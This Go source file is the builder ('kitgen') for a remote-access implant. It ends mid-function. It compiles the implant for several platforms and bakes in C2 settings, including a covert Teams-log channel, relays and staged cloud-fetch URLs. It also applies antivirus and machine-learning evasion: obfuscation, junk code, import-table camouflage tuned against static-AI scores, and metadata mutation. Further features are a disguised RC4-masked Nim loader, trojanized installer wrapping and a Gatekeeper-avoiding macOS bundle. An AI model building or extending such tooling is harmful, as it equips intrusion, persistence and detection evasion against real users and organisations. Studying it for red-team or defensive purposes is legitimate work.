package main

import (
	crand "crypto/rand"
	"encoding/base64"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"sync"
	"time"

	"internal/sync-mesh/pkg/appbundle"
	"internal/sync-mesh/pkg/loaderpack"
	"internal/sync-mesh/pkg/mutate"
)

// supportedPlatforms lists all OS/arch combinations the agent can be built for.
var supportedPlatforms = []struct {
	OS   string
	Arch string
}{
	{"linux", "amd64"},
	{"linux", "arm64"},
	{"linux", "386"},
	{"linux", "arm"},
	{"darwin", "amd64"},
	{"darwin", "arm64"},
	{"windows", "amd64"},
}

// Deployment modes (docs/archive/STAGED_PAYLOAD_BLUEPRINT_V5.md TEIL 1).
const (
	modeStageless = "stageless"  // full rascal binary (default)
	modeStaged    = "staged"     // minimal cmd/stub that cloud-fetches the rascal
	modeShellcode = "shellcode"  // PIC C stub — built by stub-src/shellcode/build.sh (+ cmd/stubpack), not kitgen
	modeNimLoader = "nim-loader" // native Nim loader wrapping an RC4-masked rascal (windows/amd64)
)

const (
	installerModeOff  = ""     // no installer wrapping (default)
	installerModeWrap = "wrap" // embed operator-supplied real installer + run it alongside the rascal (blueprint C1)
)

// defaultLoaderRC4Key is the RC4 key baked into the Nim loader (and used to mask
// the rascal payload) when --loader-key is not given. It MUST match the Nim
// loader's rd_loader.nim `rc4key {.strdefine.}` default and pkg/loaderpack's
// contract-test key. RC4 here is OBFUSCATION, not confidentiality — the key ships
// inside the loader (see pkg/loaderpack's threat-model note).
const defaultLoaderRC4Key = "sync-mesh/loader/rc4/v1"

// BuildConfig holds everything needed to generate an agent binary.
type BuildConfig struct {
	OS         string // Target GOOS
	Arch       string // Target GOARCH
	PublicKey  string // Base64-encoded Ed25519 public key (stageless only)
	OutputPath string // Where to write the output binary
	Mutate     bool   // Post-build: clean toolchain/build metadata (PE/ELF)
	MutateGoal string // "" or "fingerprint" = defeat matching; "conform" = look ordinary
	Garble     bool   // Build via garble (-tiny -seed=random: symbol obfuscation, no line tables)
	// GarbleLiterals additionally passes -literals (string-literal obfuscation,
	// not encryption: see the limits printed by --help). Opt-in: measured at
	// ~2.6x the image on this codebase. See Makefile for the numbers and for
	// what it buys (residual Win32 API-name strings).
	GarbleLiterals bool
	JunkCode       bool // Permute: inject control-flow junk functions (distinct .text per build)
	// IATCamouflage sizes the benign import-table entries --junk-code adds on
	// Windows: "" = the measured default band, "off" = none, a number = that
	// many. Measured on a rascal build (Test 108): 120 added imports took
	// EMBER2024 from 0.0837 to 0.0295 and a commercial static-AI engine from
	// 0.0948 to 0.0184 — the first lever in this tree that improves BOTH.
	IATCamouflage string

	// Mode selects the deployment artifact. Empty == modeStageless.
	Mode string
	// Staged-mode config, baked into cmd/stub via -ldflags -X. StagePSK is a
	// secret (from $MESH_PSK) — see buildLdflags for the build-host exposure note.
	StagePayloadURL string
	StageKeyURL     string
	StageArgv0      string
	StagePSK        string

	// KDFSalt, when non-empty, is baked into the key schedule (keyderiv.deploymentSalt)
	// so this engagement's keys derive under a deployment-unique salt instead of the
	// public default. It is NOT a secret (it only defeats precomputed argon2id tables),
	// but every artifact of one engagement must share it — see keyderiv.deploymentSalt.
	KDFSalt string

	// TeamsPoll, when non-empty (a Go duration), is baked into the stageless
	// rascal (main.teamsPollDefault) so it enables the covert Teams-log command
	// channel with no on-target flag. Not a secret. Ignored in staged mode.
	TeamsPoll string

	// ProfileB64, when non-empty, is a base64-encoded malleable-C2 YAML profile
	// baked into the stageless rascal (main.profileDefaultB64) so it shapes its
	// HTTP identity / timing / disguise / keying with no on-target -profile flag.
	// base64 keeps the linker -X value free of quotes/newlines. Not a secret
	// (it carries fingerprints, not keys). Ignored in staged mode.
	ProfileB64 string

	// CanaryB64, when non-empty, is a base64-encoded canary.Config baked into the
	// stageless rascal (buildtag.CanaryTokensB64) so this build carries burn
	// tripwires (DNS/HTTP/self-check/honeyfile) with no on-target flag. base64
	// keeps the linker -X value free of quotes/newlines. It is decoy-token identity
	// and self-check/reaction config only — NOT a secret. Ignored in staged mode
	// (canaries live in the full rascal, not the tiny staging stub).
	CanaryB64 string

	// Profile / Caps / BuildTags carry the capability profile (kitgen/profiles.go).
	// Profile+Caps are stamped into pkg/buildtag via -ldflags -X so the running
	// implant can report what it can do; BuildTags are the negative `nocap_*` tags
	// handed to `go build -tags`, which is what actually removes the code (and its
	// dependencies, YARA anchors and Win32 API-name strings) from the binary.
	// Empty across the board == a full build, exactly as before.
	Profile   string
	Caps      string
	BuildTags []string

	// Transport and the three overlay lists are baked into the stageless
	// rascal (main.transportDefault / yggPeersDefault / yggListenDefault /
	// yggAllowDefault) as the defaults of -transport and -ovl-peer/-listen/
	// -allow; an explicit on-target flag still wins. Comma-separated, as the
	// flags take them. An overlay Transport always brings meshAltTag into
	// BuildTags (meshTags), and the lists are only accepted beside an overlay
	// Transport (transportBake.validate): the rascal refuses them otherwise.
	// Ignored in staged mode.
	Transport string
	YggPeers  string
	YggListen string
	YggAllow  string

	// The five relay settings, baked into the stageless rascal
	// (main.rlyHostDefault / rlyLifetimeDefault / rlyIdleDefault /
	// rlySignalDefault / rlyAnytimeDefault) as the defaults of -rly-host,
	// -rly-lifetime, -rly-idle, -rly-signal and -rly-anytime. A relay
	// Transport brings relayAltTag into BuildTags (meshTags), and the five are
	// only accepted beside one (transportBake.validate). Ignored in staged
	// mode.
	//
	// RlyHost IS EMPTY IN EVERY SENSIBLE BUILD, and that is the point rather
	// than an omission: the relay front end's hostname is the strongest YARA
	// material this transport produces, which is why the capability sits
	// behind a build tag at all, and the rascal's -rly-host therefore defaults
	// to the empty string so the name is never a flag default in an untagged
	// binary. Baking one puts it back into the artefact's string table. It is
	// allowed — a lab run against another partition needs it — and it earns a
	// lint warning.
	//
	// RlyIdle is a Go duration STRING (90s, 2m), not milliseconds, because
	// that is what the rascal's own -rly-idle parses and all a -X stamp can
	// write. It is a BURST knob: the rascal refuses it under -rly-lifetime
	// persistent rather than silently eating it, and the profile lint catches
	// that combination at build time.
	//
	// RlyAnytime disables the CONTINUOUS work-hours gate on the relay
	// transport. A false one is not stamped at all (see buildLdflags). The
	// operator-side hub preset sets it deliberately, because the hub's
	// availability and the beacon's office hours are unrelated questions; a
	// target-host kit should not.
	RlyHost     string
	RlyLifetime string
	RlyIdle     string
	RlySignal   string
	RlyAnytime  bool

	// AppBundle, when true (darwin only), wraps the freshly built rascal in a
	// macOS `.app` bundle (mac-10, pkg/appbundle) alongside the raw binary. The
	// bundle is UNSIGNED — see the honesty note printed after packaging.
	AppBundle bool
	AppName   string // .app display/bundle name (default: output stem)
	BundleID  string // CFBundleIdentifier (default: com.example.<name>)
	AppAgent  bool   // LSUIElement: run as a background agent (no Dock icon)

	// nim-loader mode (modeNimLoader) config. The stageless rascal is built as
	// normal (public key + profile baked), then RC4-masked and disguise-wrapped by
	// pkg/loaderpack and compiled into a native Nim PE via mingw. windows/amd64 only.
	LoaderDisguise string // pkg/loaderpack profile name (default "teams")
	LoaderKey      string // RC4 obfuscation key (default defaultLoaderRC4Key)
	LoaderSidecar  bool   // ship the disguised blob as a sidecar file instead of embedding it in the loader PE
	// Independent overrides of values otherwise taken from the disguise profile.
	LoaderProcName string // dropped rascal-image name (default: profile ProcName, e.g. Update.exe)
	LoaderDataName string // on-disk disguised-blob filename (default: profile DataName; mainly for sidecar)
	RascalDropDir  string // drop the rascal here instead of %TEMP% (empty = temp)

	// Installer wrapper mode (nim-loader only, blueprint Phase C1). When
	// InstallerMode == installerModeWrap, the operator-supplied REAL installer at
	// InstallerBinary is RC4-masked and embedded alongside the rascal; the loader
	// runs the installer (visible) AND drops+starts the rascal. Scope-gated,
	// default-deny: the framework NEVER ships or downloads a third-party installer
	// — the operator supplies their own authorized copy and bears authorization.
	InstallerMode   string // "" / installerModeOff (default) or installerModeWrap
	InstallerBinary string // path to the operator's real installer (required for wrap)
	InstallerName   string // dropped installer filename (default: basename of InstallerBinary)
	// Wrapper launch knobs (all wrap-only; passed to the Nim loader as defines).
	InstallerArgs    string // command-line args for the real installer (e.g. "/S /quiet")
	InstallerDropDir string // drop the installer here instead of %TEMP% (empty = temp)
	InstallerHidden  bool   // start the installer with a hidden window (pair with silent args)
	InstallerWait    bool   // block until the installer exits before continuing
	RascalFirst      bool   // start the rascal BEFORE the installer (default: installer first)
	RascalDelayMs    int    // sleep this many ms before starting the rascal (0 = none)
	RascalGate       bool   // start the rascal ONLY if the installer exits 0 (forces a wait)

	// ML-metadata / syscall hardening (nim-loader only). All opt-in; a build with
	// none of these set is byte-identical to the previous loader. Inspired by
	// NimSyscallPacker (BSD-3) + the EMBER2024 ML-evasion write-up; implemented in
	// loader/nim/{strobf,camouflage,syscalls}.nim.
	LoaderStrObf           bool // -d:strobf: compile-time XOR string obfuscation (no plaintext literals)
	LoaderCamouflage       bool // -d:camouflage: pad the IAT with benign imports across 5 DLLs
	LoaderCamouflageMask   int  // -d:camouflageMask: benign-import selector (0 = fresh random per build)
	LoaderIndirectSyscalls bool // -d:indirectSyscalls: route sleep-mask Virtual* via an ntdll syscall gadget
}

// ValidateConfig checks that the build configuration is valid.
func ValidateConfig(cfg *BuildConfig) error {
	valid := false
	for _, p := range supportedPlatforms {
		if p.OS == cfg.OS && p.Arch == cfg.Arch {
			valid = true
			break
		}
	}
	if !valid {
		return fmt.Errorf("unsupported platform: %s/%s (run 'kitgen list' to see options)", cfg.OS, cfg.Arch)
	}

	// A `.app` bundle only makes sense for a macOS payload.
	if cfg.AppBundle && cfg.OS != "darwin" {
		return fmt.Errorf("--app-bundle is only valid with --os darwin (got %s)", cfg.OS)
	}

	// Validate each comma-separated public key
	keys := strings.Split(cfg.PublicKey, ",")
	for _, k := range keys {
		k = strings.TrimSpace(k)
		if k == "" {
			continue
		}
		decoded, err := base64.StdEncoding.DecodeString(k)
		if err != nil {
			return fmt.Errorf("invalid public key (must be base64): %w", err)
		}
		if len(decoded) != 32 {
			return fmt.Errorf("invalid public key size: got %d bytes, want 32 (Ed25519)", len(decoded))
		}
	}

	return nil
}

// sanitizeBundleWord lowercases and strips a name to the [a-z0-9] set for use as
// a reverse-DNS CFBundleIdentifier component.
func sanitizeBundleWord(s string) string {
	var b strings.Builder
	for _, r := range strings.ToLower(s) {
		if (r >= 'a' && r <= 'z') || (r >= '0' && r <= '9') {
			b.WriteRune(r)
		}
	}
	if b.Len() == 0 {
		return "app"
	}
	return b.String()
}

// buildTarget returns the Go package path to compile for cfg.Mode.
func buildTarget(cfg *BuildConfig) string {
	if cfg.Mode == modeStaged {
		return "./cmd/stub"
	}
	return "./rascal"
}

// buildLdflags assembles the -ldflags string for cfg.Mode. Staged mode bakes
// the staging config into cmd/stub via -X main.*; stageless bakes the operator
// signing public key into the rascal. ldExtra is the permutation stamp.
//
// BUILD-HOST NOTE: -ldflags values are visible in the transient `go build`
// argv on the operator's build host (ps / /proc). For stageless that value is a
// PUBLIC key (harmless); for staged it includes the PSK. This is build-time on
// the operator's own machine, not on-target — but avoid building staged stubs
// on a shared/untrusted host. The baked PSK is never on the on-target argv.
func buildLdflags(cfg *BuildConfig, ldExtra string) string {
	// A per-deployment KDF salt (if set) is baked into BOTH modes: the staged stub
	// and the stageless rascal must stretch the PSK under the same salt or their
	// keys and PSK-derived identifiers diverge. It is not a secret, so its presence
	// on the transient build argv is harmless.
	if cfg.KDFSalt != "" {
		ldExtra += fmt.Sprintf(" -X 'internal/sync-mesh/pkg/keyderiv.deploymentSalt=%s'", cfg.KDFSalt)
	}
	if cfg.Mode == modeStaged {
		ld := fmt.Sprintf("-s -w -X 'main.payloadURL=%s' -X 'main.keyURL=%s' -X 'main.psk=%s'",
			cfg.StagePayloadURL, cfg.StageKeyURL, cfg.StagePSK)
		if cfg.StageArgv0 != "" {
			ld += fmt.Sprintf(" -X 'main.argv0=%s'", cfg.StageArgv0)
		}
		return ld + ldExtra
	}
	if cfg.TeamsPoll != "" {
		// Baked only into the stageless rascal; the staged branch returned above.
		ldExtra += fmt.Sprintf(" -X 'main.teamsPollDefault=%s'", cfg.TeamsPoll)
	}
	if cfg.ProfileB64 != "" {
		// Base64 (no quotes/newlines/spaces), so it's safe inside the -X value's
		// single-quoted token. Decoded back to YAML by the rascal at startup.
		ldExtra += fmt.Sprintf(" -X 'main.profileDefaultB64=%s'", cfg.ProfileB64)
	}
	if cfg.CanaryB64 != "" {
		// Base64 canary.Config (no quotes/newlines/spaces). Decoded by the rascal
		// at startup to arm the burn tripwires. Stageless only.
		ldExtra += fmt.Sprintf(" -X 'internal/sync-mesh/pkg/buildtag.CanaryTokensB64=%s'", cfg.CanaryB64)
	}
	// Capability profile stamp (kitgen/profiles.go). Generic words, no secret: the
	// implant reports them in `info` so the operator can see what a checked-in
	// peer can actually do, and the controller greys out the rest. Only stamped
	// for a scoped build — a full build leaves both empty and reports "full/all".
	if cfg.Profile != "" && cfg.Profile != "full" {
		ldExtra += fmt.Sprintf(" -X 'internal/sync-mesh/pkg/buildtag.Profile=%s'", cfg.Profile)
	}
	if cfg.Caps != "" {
		ldExtra += fmt.Sprintf(" -X 'internal/sync-mesh/pkg/buildtag.Caps=%s'", cfg.Caps)
	}
	// Transport defaults (stageless only). The values are checked for single
	// quotes at parse time (transportBake.validate). Each is stamped only when
	// set, so an unset one leaves the rascal's own flag default. The names are
	// bakedTransportSymbols and bakedRlySymbols, which
	// TestTransportStampsAreDeclaredInTheRepoRascal and
	// TestRlyStampsAreDeclaredInTheRascal hold equal to this list — the linker
	// drops an -X whose target does not exist without a word.
	//
	// RlyAnytime IS STAMPED ONLY WHEN TRUE, and "false" is never written.
	// Empty means "the flag's own default" to the rascal, where a literal
	// "false" would mean the operator asked for no bypass — and the rascal
	// refuses an asked-for relay setting under a non-relay transport, so a
	// "false" stamp would turn a question nobody raised into a kit that will
	// not start.
	for _, s := range []struct{ name, val string }{
		{"transportDefault", cfg.Transport},
		{"yggPeersDefault", cfg.YggPeers},
		{"yggListenDefault", cfg.YggListen},
		{"yggAllowDefault", cfg.YggAllow},
		{"rlyHostDefault", cfg.RlyHost},
		{"rlyLifetimeDefault", cfg.RlyLifetime},
		{"rlyIdleDefault", cfg.RlyIdle},
		{"rlySignalDefault", cfg.RlySignal},
		{"rlyAnytimeDefault", boolStamp(cfg.RlyAnytime)},
	} {
		if s.val != "" {
			ldExtra += fmt.Sprintf(" -X 'main.%s=%s'", s.name, s.val)
		}
	}
	return fmt.Sprintf("-s -w -X 'internal/sync-mesh/pkg/signing.publicKeyB64=%s'%s", cfg.PublicKey, ldExtra)
}

// boolStamp renders a baked boolean for a linker -X, whose value can only be a
// string. False becomes the EMPTY string and not "false", so the stamp is
// skipped entirely: see the note in buildLdflags for why those two are not the
// same thing to the rascal. "true" is strconv.ParseBool's own spelling, which
// is what rascal/transport_flags.go's rlyBakedBool reads it with.
func boolStamp(b bool) string {
	if b {
		return "true"
	}
	return ""
}

// Build generates an agent binary for the given configuration.
func Build(cfg *BuildConfig) error {
	if err := ValidateConfig(cfg); err != nil {
		return err
	}

	// Step 1: Ensure Go toolchain is extracted.
	fmt.Println("[*] Checking toolchain...")
	if err := ensureToolchain(); err != nil {
		return err
	}

	gobin, err := goBin()
	if err != nil {
		return err
	}
	root, err := goRoot()
	if err != nil {
		return err
	}

	// Step 2: Extract source to temp workspace.
	fmt.Println("[*] Preparing workspace...")
	tmpDir, err := os.MkdirTemp("", "kitgen-build-*")
	if err != nil {
		return fmt.Errorf("failed to create temp directory: %w", err)
	}
	defer os.RemoveAll(tmpDir)

	src, err := sourceSnapshot()
	if err != nil {
		return err
	}
	if err := extractTarGz(src, tmpDir); err != nil {
		return fmt.Errorf("source extraction failed: %w", err)
	}

	// Fail LOUDLY on a stale embedded snapshot rather than silently shipping a
	// build whose -tags were ignored and whose -X stamps were dropped
	// (kitgen/preflight_snapshot.go).
	if err := preflightSnapshot(cfg, tmpDir); err != nil {
		return err
	}

	// Resolve output path to absolute (go build runs from tmpDir).
	outPath, err := filepath.Abs(cfg.OutputPath)
	if err != nil {
		return fmt.Errorf("invalid output path: %w", err)
	}

	// Step 3: Apply binary permutation for per-build unique hashes. With
	// --junk-code this also injects control-flow junk functions so .text (not
	// only .data) differs per build.
	if cfg.JunkCode {
		fmt.Println("[*] Applying binary permutation (+ control-flow junk code)...")
	} else {
		fmt.Println("[*] Applying binary permutation...")
	}
	ldExtra, err := permute(tmpDir, cfg.JunkCode, cfg.OS, cfg.IATCamouflage)
	if err != nil {
		return fmt.Errorf("permutation failed: %w", err)
	}

	// Step 4: Build the agent with animation.
	ldflags := buildLdflags(cfg, ldExtra)

	// nim-loader mode wraps the freshly built stageless rascal (public key + profile
	// baked by buildLdflags/buildTarget above) in a native Nim PE. It builds the
	// rascal to a temp path, RC4-masks + disguise-wraps it via pkg/loaderpack, then
	// cross-compiles the loader to outPath. Handled end-to-end here so it never
	// touches the go-only mutate/appbundle steps below.
	if cfg.Mode == modeNimLoader {
		return buildNimLoader(cfg, gobin, root, tmpDir, ldflags, outPath)
	}

	elapsed, err := compileGo(cfg, gobin, root, tmpDir, ldflags, outPath)
	if err != nil {
		return err
	}

	// Step 5 (optional): post-build metadata mutation, in one of two goals that
	// disagree with each other. Neither touches a byte the OS loader consults,
	// so the binary runs unchanged either way; no-op on formats that cannot be
	// safely edited (e.g. darwin/Mach-O).
	//
	// WHICH GOAL IS NOT A DETAIL, so the choice is printed rather than implied.
	// fingerprint-removal defeats hash and signature MATCHING, which is its
	// stated job and which it does. Measured against other defences it costs:
	// of 171 PEs in System32 it leaves a Go binary unique on 4 properties where
	// untouched it is unique on 3, and on two static-AI models it raised the
	// malware score. The conformity goal is the other direction. An operator
	// cannot pick well without being told the pass has a direction at all.
	if cfg.Mutate {
		fmt.Println("[*] Cleaning binary metadata...")
		if mut := mutate.FormatForOS(cfg.OS); mut == mutate.FormatUnsupported {
			fmt.Printf("    (skipped: %s produces no PE/ELF to mutate)\n", cfg.OS)
		} else {
			opts := mutate.Options{}
			switch cfg.MutateGoal {
			case "", "fingerprint":
				fmt.Println("    goal: fingerprint-removal — defeats hash/signature matching.")
				fmt.Println("          --mutate=conform targets header-anomaly hunting and")
				fmt.Println("          static ML instead; the two disagree per field.")
			case "conform":
				opts = mutate.Conformity()
				fmt.Println("    goal: conformity — look like ordinary installed software.")
				fmt.Println("          Keeps the section names and table a signature could")
				fmt.Println("          match on; --mutate=fingerprint is the other direction.")
			default:
				return fmt.Errorf("unknown --mutate goal %q (fingerprint | conform)", cfg.MutateGoal)
			}
			rep, err := mutate.FileWith(outPath, opts)
			if err != nil {
				return fmt.Errorf("metadata mutation failed: %w", err)
			}
			fmt.Printf("    %s\n", rep)
		}
	}

	// Step 6 (optional, darwin): wrap the rascal in a macOS .app bundle so it can
	// be delivered as a double-clickable app (mac-10). The raw binary is kept; the
	// bundle is written next to it. It is UNSIGNED — Gatekeeper will block/prompt
	// on it IF the target acquires a com.apple.quarantine attribute, which a
	// non-quarantining transport (a mounted SMB share via `kitgen smb-serve`, an
	// internal copy) avoids. Signing/notarization is a documented rest-gap.
	if cfg.AppBundle {
		appName := cfg.AppName
		if appName == "" {
			appName = strings.TrimSuffix(filepath.Base(outPath), filepath.Ext(outPath))
		}
		bundleID := cfg.BundleID
		if bundleID == "" {
			bundleID = "com.example." + sanitizeBundleWord(appName)
		}
		bundlePath, berr := appbundle.Build(outPath, appbundle.Config{
			AppName:  appName,
			BundleID: bundleID,
			Agent:    cfg.AppAgent,
		}, filepath.Dir(outPath))
		if berr != nil {
			return fmt.Errorf("app-bundle packaging failed: %w", berr)
		}
		fmt.Printf("[*] Packaged .app bundle: %s\n", bundlePath)
		fmt.Println("    ⚠  UNSIGNED bundle. On a default Mac it launches without a Gatekeeper")
		fmt.Println("       prompt ONLY if it reaches the target WITHOUT a com.apple.quarantine")
		fmt.Println("       attribute (mounted SMB share / internal copy — not a browser/Mail")
		fmt.Println("       download). Verify on-target with the `gatekeeper` peer command.")
		if bundleID == "com.example."+sanitizeBundleWord(appName) {
			fmt.Println("    ⚠  Using the default CFBundleIdentifier — pass --bundle-id to blend in.")
		}
	}

	// Print result.
	info, _ := os.Stat(outPath)
	sizeMB := float64(info.Size()) / (1024 * 1024)

	fmt.Println()
	if cfg.Mode == modeStaged {
		fmt.Printf("[✓] Staged stub ready  %s/%s  %.1f MB  %.1fs\n", cfg.OS, cfg.Arch, sizeMB, elapsed.Seconds())
		fmt.Printf("    Output:  %s\n", cfg.OutputPath)
		fmt.Printf("    Fetches: %s\n", cfg.StagePayloadURL)
		fmt.Println("    Next:    build the full rascal, then `kitgen stage upload` the sealed")
		fmt.Println("             payload to the same URLs with the same $MESH_PSK.")
		fmt.Println()
		return nil
	}

	keyShort := cfg.PublicKey
	if len(keyShort) > 28 {
		keyShort = keyShort[:12] + "..." + keyShort[len(keyShort)-8:]
	}
	fmt.Printf("[✓] Rascal ready  %s/%s  %.1f MB  %.1fs\n", cfg.OS, cfg.Arch, sizeMB, elapsed.Seconds())
	fmt.Printf("    Output: %s\n", cfg.OutputPath)
	fmt.Printf("    Key:    %s\n", keyShort)
	if cfg.Garble {
		if cfg.GarbleLiterals {
			fmt.Println("    Build:  garble (-literals -tiny -seed=random) — obfuscated symbols + obfuscated literals")
			fmt.Println("            ⚠ -literals roughly TRIPLES the image (measured 31.8 -> 87.5 MB); it buys the")
			fmt.Println("              removal of the residual x/sys Win32 API-name strings a capset cannot drop.")
			// WHAT -literals DOES NOT COVER, read out of garble v0.18.0's own
			// source and README rather than inferred, and re-read there when the
			// pin moved off v0.17.0: MinSize 8 and MaxSize 2<<10 are byte-identical
			// in both (internal/literals/literals.go:22,25), and the const-decl and
			// reversibility limits are README lines 75-79. This used to say
			// "ENCRYPTED literals", which invites an operator to read it as
			// confidentiality; it is obfuscation with four documented holes, and
			// a `strings` run on the output will show them.
			fmt.Println("            ⚠ NOT every literal, and not encryption. garble's own limits:")
			fmt.Println("              · shorter than 8 bytes      — skipped (internal/literals MinSize)")
			fmt.Println("              · larger than 2 KiB         — skipped (MaxSize)")
			fmt.Println("              · anything in a const decl  — impossible, resolved at compile time")
			fmt.Println("              · and per garble's README, reversible \"given enough effort\"")
		} else {
			fmt.Println("    Build:  garble (-tiny -seed=random) — obfuscated symbols, line tables dropped")
			fmt.Println("            (string literals stay plaintext; add --garble-literals to obfuscate them at ~3x size)")
		}
	}
	if cfg.JunkCode {
		fmt.Println("    Junk:   control-flow junk code injected — distinct .text/basic blocks per build")
	}
	fmt.Println()

	return nil
}

// compileGo runs `go build` for cfg into goOutPath (absolute) with the given
// ldflags, animating while it works, and returns the wall-clock elapsed time.
// Factored out of Build so the nim-loader flow can reuse the exact same toolchain,
// env, target and permutation ldflags to produce its embedded rascal payload.
func compileGo(cfg *BuildConfig, gobin, root, tmpDir, ldflags, goOutPath string) (time.Duration, error) {
	buildArgs := []string{
		"build",
		"-ldflags", ldflags,
		"-mod=vendor",
		"-trimpath",
		"-o", goOutPath,
		buildTarget(cfg),
	}
	// Capability profile: the negative `nocap_*` tags are what actually drop the
	// gated packages (and with them their dependencies, strings and API names).
	// Inserted before -o so it also applies to the garble path, which prepends its
	// own flags to this same slice.
	if len(cfg.BuildTags) > 0 {
		buildArgs = []string{
			"build",
			"-tags", strings.Join(cfg.BuildTags, ","),
			"-ldflags", ldflags,
			"-mod=vendor",
			"-trimpath",
			"-o", goOutPath,
			buildTarget(cfg),
		}
	}

	var cmd *exec.Cmd
	if cfg.Garble {
		// Symbol + literal obfuscation via garble (blueprint A1, `--garble`). garble
		// wraps a Go build: it obfuscates package/func/var names, encrypts string
		// literals (-literals), and with -tiny drops line tables / extra metadata,
		// yielding a binary with far fewer clear symbols per build (-seed=random →
		// distinct obfuscation each run, complementing the -X permutation).
		// Honest preflight — no silent fallback to plain `go build` (that would
		// quietly ship an UN-obfuscated binary the operator asked to harden):
		garble, err := exec.LookPath("garble")
		if err != nil {
			return 0, fmt.Errorf("--garble needs the garble obfuscator on the build host (go install mvdan.cc/garble@latest): %w", err)
		}
		// garble flags precede the `build` subcommand; the build flags follow.
		// -tiny only by DEFAULT: -literals replaces string literals with
		// expressions that resolve at run time and emits a decoder per site,
		// which measured 31.8 -> 87.5 MB on this codebase and makes in-memory
		// delivery impractical. Not "every" literal: garble's own
		// internal/literals skips anything under MinSize=8 bytes or over
		// MaxSize=2 KiB, and const declarations are resolved by the compiler
		// before garble sees them. Opt in with --garble-literals when the
		// residual-API-string win is worth the image size (see Makefile).
		gflags := []string{"-tiny", "-seed=random"}
		if cfg.GarbleLiterals {
			gflags = append([]string{"-literals"}, gflags...)
		}
		gargs := append(gflags, buildArgs...)
		cmd = exec.Command(garble, gargs...)
	} else {
		cmd = exec.Command(gobin, buildArgs...)
	}
	cmd.Dir = tmpDir
	cmd.Env = buildEnv(root, cfg.OS, cfg.Arch, tmpDir)
	if cfg.Garble {
		// garble shells out to `go` itself — make sure it drives the SAME embedded
		// toolchain kitgen extracted (fixed target Go version), not a stray host go.
		cmd.Env = prependEnvPath(cmd.Env, filepath.Dir(gobin))
	}

	start := time.Now()
	var buildErr error
	var wg sync.WaitGroup
	wg.Add(1)
	go func() {
		defer wg.Done()
		buildErr = cmd.Run()
	}()

	done := make(chan struct{})
	go func() {
		wg.Wait()
		close(done)
	}()
	animateCompile(cfg.OS, cfg.Arch, done)

	elapsed := time.Since(start)
	if buildErr != nil {
		return elapsed, fmt.Errorf("compilation failed: %w", buildErr)
	}
	return elapsed, nil
}

// randomCamouflageMask returns a fresh IAT-camouflage selector for per-build
// polymorphism. It sets random bits across the loader's benign-import pool but
// FORCES at least one bit in each of the five non-kernel32 DLL groups so every
// build keeps a full 5-DLL "ordinary application" import profile — only WHICH
// functions vary, not which DLLs. Bit groups mirror loader/nim/camouflage.nim:
// kernel32 0-3, user32 4-11, gdi32 12-13, advapi32 14-15, shell32 16-17, version 18.
func randomCamouflageMask() int {
	var b [4]byte
	if _, err := crand.Read(b[:]); err != nil {
		return 0x7FFFF // full pool: safe, non-random fallback
	}
	mask := int(uint32(b[0]) | uint32(b[1])<<8 | uint32(b[2])<<16 | uint32(b[3])<<24)
	mask &= 0x7FFFF // 19 valid bits
	// Guarantee coverage of each non-kernel DLL group (else the linker could drop
	// a DLL and make the profile look sparse).
	force := func(lo, hi int) {
		any := false
		for i := lo; i <= hi; i++ {
			if mask&(1<<i) != 0 {
				any = true
				break
			}
		}
		if !any {
			mask |= 1 << lo
		}
	}
	force(4, 11)    // user32
	force(12, 13)   // gdi32
	force(14, 15)   // advapi32
	force(16, 17)   // shell32
	mask |= 1 << 18 // version (single bit)
	return mask
}

// buildNimLoader implements --mode nim-loader: build the stageless rascal (public
// key + evasion profile already baked into ldflags by the caller), RC4-mask and
// disguise-wrap it with pkg/loaderpack, then cross-compile the native Nim loader
// (loader/nim, carried in the embedded source archive) into a Windows PE via
// mingw-w64. All three toolchains (go, nim, mingw) are BUILD-HOST only — the
// target runs the resulting PE and needs none of them. windows/amd64 only.
func buildNimLoader(cfg *BuildConfig, gobin, root, tmpDir, ldflags, loaderOut string) error {
	if cfg.OS != "windows" || cfg.Arch != "amd64" {
		return fmt.Errorf("--mode nim-loader targets windows/amd64 only (got %s/%s); the Nim loader executes a Windows PE", cfg.OS, cfg.Arch)
	}

	// External build-host toolchains. Fail with a clear message (not a stack trace)
	// when absent: unlike the shellcode mode (which kitgen does not build at all)
	// this mode IS buildable here, but only where nim + mingw are installed.
	nim, err := exec.LookPath("nim")
	if err != nil {
		return fmt.Errorf("--mode nim-loader needs the Nim compiler on the build host (brew install nim / choosenim): %w", err)
	}
	mingw := os.Getenv("MINGW_GCC")
	if mingw == "" {
		mingw = "x86_64-w64-mingw32-gcc"
	}
	if _, err := exec.LookPath(mingw); err != nil {
		return fmt.Errorf("--mode nim-loader needs the mingw-w64 cross-gcc %q on the build host (brew install mingw-w64), or set $MINGW_GCC: %w", mingw, err)
	}

	// The loader nim source travels in the embedded source archive (the Makefile
	// adds loader/nim/*.nim). A kitgen built before that will not carry it.
	nimDir := filepath.Join(tmpDir, "loader", "nim")
	if _, err := os.Stat(filepath.Join(nimDir, "rd_loader.nim")); err != nil {
		return fmt.Errorf("loader nim source missing from the embedded archive (%s) — rebuild kitgen with `make kitgen` from a tree that includes loader/nim/: %w", nimDir, err)
	}

	// Resolve the disguise profile (default teams) + RC4 key.
	disguiseName := cfg.LoaderDisguise
	if disguiseName == "" {
		disguiseName = loaderpack.DefaultProfile
	}
	prof, ok := loaderpack.Lookup(disguiseName)
	if !ok {
		return fmt.Errorf("unknown --loader-disguise %q (available: %v)", disguiseName, loaderpack.ProfileNames())
	}
	key := cfg.LoaderKey
	if key == "" {
		key = defaultLoaderRC4Key
	}

	// Installer wrapper mode (blueprint C1). Scope-gated / default-deny: only when
	// the operator explicitly passes --installer-mode wrap AND supplies their own
	// authorized installer via --installer-binary. The framework never ships or
	// downloads a third-party installer. Read + validate it up front so we fail
	// before the (slow) rascal build if the path is wrong.
	wrap := cfg.InstallerMode == installerModeWrap
	var installerArtifact []byte
	var installerDropName string
	if wrap {
		if cfg.InstallerBinary == "" {
			return fmt.Errorf("--installer-mode wrap requires --installer-binary <path> (the operator's own authorized installer; the framework ships none)")
		}
		instBytes, err := os.ReadFile(cfg.InstallerBinary)
		if err != nil {
			return fmt.Errorf("read --installer-binary %q: %w", cfg.InstallerBinary, err)
		}
		if len(instBytes) == 0 {
			return fmt.Errorf("--installer-binary %q is empty", cfg.InstallerBinary)
		}
		installerDropName = cfg.InstallerName
		if installerDropName == "" {
			installerDropName = filepath.Base(cfg.InstallerBinary)
		}
		// Same wire format as the rascal: framed len||RC4, raw disguise (the loader
		// recovers it with dRaw). RC4 is obfuscation, not confidentiality.
